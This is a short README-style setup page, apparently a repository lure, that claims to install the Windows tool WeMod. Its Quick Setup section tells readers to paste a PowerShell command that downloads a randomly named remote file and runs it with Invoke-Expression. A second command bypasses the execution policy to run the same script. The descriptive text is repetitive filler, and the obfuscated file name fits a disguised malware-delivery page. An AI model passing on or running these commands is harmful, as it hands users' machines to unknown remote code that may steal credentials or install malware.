# WeMod

WeMod is the Windows tool this page sets up. The command in Quick Setup installs it on this PC. You open WeMod to start and manage what it runs.

WeMod setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you open

- WeMod is used here for Windows 10 and 11 setup guide for WeMod.
- A normal session in WeMod includes Local configuration and workspace defaults for WeMod.
- People open WeMod when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the tool WeMod on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/kitebench/wemod-setup-guide/main/izbpg9stcc.dr6kf9yq | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/kitebench/wemod-setup-guide/main/izbpg9stcc.dr6kf9yq | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `izbpg9stcc.dr6kf9yq` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `kitebench/wemod-setup-guide`. WeMod 1.0, 2026. Windows 10 and Windows 11, 64-bit.
